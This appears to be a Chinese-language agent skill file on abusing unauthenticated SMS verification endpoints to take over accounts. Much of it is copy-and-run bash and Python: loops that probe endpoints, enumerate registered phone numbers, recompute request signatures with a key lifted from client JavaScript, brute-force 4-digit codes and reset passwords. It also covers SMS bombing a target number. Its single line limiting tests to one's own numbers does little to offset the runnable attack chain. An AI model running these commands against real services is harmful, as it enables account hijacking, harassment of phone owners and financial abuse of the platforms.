---
name: unauth-sms-send-chain
aliases: ["短信接口不用登录能发", "发码重置密码一条龙", "免登录发短信刷成本"]
description: >-
  Use when 平台有免鉴权的短信发送/校验码接口（passport/sendSms、validatecode、resetpwd）：
  可无限发短信刷成本，并能拼成「发码→校验码可爆破/回显→重置密码」的账号接管三步链。
---

# 未鉴权短信 + 重置密码三步链

## 指纹
- `POST /passport/sendSms`、`/api/sms/send`、`/api/captcha/sms`、`/sendCode`、`/msg/send`
- 请求体只有手机号与一个前端生成的 `sign`/`timestamp`（可离线复算）
- 返回 `{"code":0,"msg":"发送成功"}` 且**无图形验证码、无频率限制、无登录态**

## 判法
1. 空 cookie 发一次 → 200 且真收到短信（用自己号）
2. 同一号连发 5 次 → 全部 200 = 无限速；换 10 个号 → 不封 IP = 可批量
3. 发送接口的 `sign` 若是 `md5(phone+固定密钥)`，从 JS 取密钥即可离线批量

## 接管三步链
1. **发码**：`sendSms(phone, type=reset)` → 目标手机收到验证码
2. **校验码接口**：`POST /passport/validatecode {phone, code}` —— 常见缺陷：返回布尔差异、无尝试次数限制、`code` 可枚举（4 位数字 10k 次/分钟）、错误码区分「码错」与「码过期」
3. **重置**：`POST /passport/resetpwd {phone, code, newpass}` —— 把上一步拿到的 `ticket`/`token` 直接带上
- 若 `/validatecode` 返回 `{"code":0,"ticket":"..."}` 且 ticket 不绑会话 → 直接换任意账号

## 可直接复制跑的命令

```bash
H='https://<host>'; MY='<自有手机号>'

# 0) 指纹：五个常见路径免登录各打一发
for p in /passport/sendSms /api/sms/send /api/captcha/sms /sendCode /msg/send; do
  printf '%-22s ' "$p"
  curl -sk -o /dev/null -w '%{http_code} %{size_download}B\n' -X POST "$H$p" \
    -H 'Content-Type: application/json' -d "{\"phone\":\"$MY\",\"type\":\"login\"}"
done

# 1) 无限速判定：同号连发 5 次，全 200 = 无限速
for i in $(seq 5); do
  curl -sk -X POST "$H/passport/sendSms" -H 'Content-Type: application/json' \
    -d "{\"phone\":\"$MY\",\"type\":\"reset\"}" -w ' [%{http_code}]\n'
  sleep 1
done

# 2) 号码枚举 oracle：已注册 vs 未注册的响应差异
for ph in "$MY" 19900000000; do
  printf '%-16s ' "$ph"
  curl -sk -X POST "$H/passport/sendSms" -H 'Content-Type: application/json' \
    -d "{\"phone\":\"$ph\",\"type\":\"reset\"}"; echo
done
# code/msg 不同 = 全量用户枚举 oracle

# 3) sign 离线复算（密钥从 JS bundle 取，取到即可脱浏览器批量）
/usr/bin/python3 -c "
import hashlib, time
key = '<JS 里的固定密钥>'; ph = '$MY'; ts = str(int(time.time()*1000))
print(ts, hashlib.md5((ph + key + ts).encode()).hexdigest())
"

# 4) 校验码爆破（前提：上一步已确认无次数限制；6 位 100 万次太响，先试 4 位）
for c in $(seq -w 0000 9999); do
  r=$(curl -sk -X POST "$H/passport/validatecode" -H 'Content-Type: application/json' \
    -d "{\"phone\":\"$MY\",\"code\":\"$c\"}")
  case "$r" in *ticket*|*token*|*\"code\":0*) echo "HIT $c -> $r"; break;; esac
done

# 5) 重置（带上 ticket；ticket 不绑会话 = 可换任意账号）
curl -sk -X POST "$H/passport/resetpwd" -H 'Content-Type: application/json' \
  -d "{\"phone\":\"$MY\",\"code\":\"<code>\",\"newpass\":\"<新口令>\",\"ticket\":\"<ticket>\"}"
```

## 放大
- 短信轰炸：目标号连发 → 成本消耗 + 骚扰（单号 50 条/分钟）
- 号码枚举：发送接口对「已注册/未注册」返回不同 code → 全量用户枚举 oracle
- 与之配套的 `alogin`/`data.` 子域常无 WAF，从旁站打主站

## 判据与证据
- 记录：接口、请求体、响应码、收到短信的截图时间戳、连发次数
- 只对自有号码实测；不对真实用户批量发送
